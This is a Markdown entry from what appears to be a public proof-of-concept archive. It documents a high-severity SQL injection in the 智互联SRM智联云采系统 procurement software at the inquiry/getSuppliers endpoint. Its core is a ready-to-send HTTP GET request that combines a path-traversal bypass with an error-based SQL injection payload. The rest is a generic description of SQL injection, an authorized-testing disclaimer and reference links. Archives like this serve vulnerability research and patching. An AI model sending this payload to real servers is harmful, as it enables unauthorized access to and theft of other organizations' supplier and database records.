---
title: 智互联SRM智联云采系统 inquiry/getSuppliers SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 智互联SRM智联云采系统
published: '2024-11-18'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/e4f19912-88eb-4da9-879c-c32707ff10d2
biupoc_url: https://poc.biu.life/ti/jTl6_936Ez5oh7lt4RDHH9XjY7cm4KtPAGrPdj3Ds5qz2iB6y_mjATg8CTTW4POwW47IUC2sSyHR2sJG7Owhn12JFwLkJbYHwAQjAM1dbz64MDwli2dp8xEGYZw9Cw
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FgetSuppliers%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1858456344703320066
- https://blog.csdn.net/2303_77176437/article/details/143887975
- https://cn-sec.com/archives/3414630.html
- https://blog.csdn.net/mashiro_hibiki/article/details/144032790
- https://gitea.com/Run0nceEx/POC
- https://github.com/eeeeeeeeee-code/POC
- https://ddpoc.com/DVB-2024-8480.html
---

# 智互联SRM智联云采系统 inquiry/getSuppliers SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jTl6_936Ez5oh7lt4RDHH9XjY7cm4KtPAGrPdj3Ds5qz2iB6y_mjATg8CTTW4POwW47IUC2sSyHR2sJG7Owhn12JFwLkJbYHwAQjAM1dbz64MDwli2dp8xEGYZw9Cw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：智互联SRM智联云采系统
- **收录日期**：2024-11-18
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /adpweb/static/%2e%2e;/a/srm/inquiry/getSuppliers?code=1%27+AND+GTID_SUBSET%28CONCAT%280x7178767871%2C%28SELECT+%28ELT%287973%3D7973%2C1%29%29%29%2C0x7170707671%29%2C7973%29--+AAA&name=1 HTTP/1.1
```

独立文件：[`pocs/2024/2024_智互联srm智联云采系统-inquiry-getsuppliers-sql注入漏洞.http`](../../pocs/2024/2024_智互联srm智联云采系统-inquiry-getsuppliers-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/e4f19912-88eb-4da9-879c-c32707ff10d2
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FgetSuppliers%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.secevery.com/toBugInfo?id=1858456344703320066
- https://blog.csdn.net/2303_77176437/article/details/143887975
- https://cn-sec.com/archives/3414630.html
- https://blog.csdn.net/mashiro_hibiki/article/details/144032790
- https://gitea.com/Run0nceEx/POC
- https://github.com/eeeeeeeeee-code/POC
- https://ddpoc.com/DVB-2024-8480.html
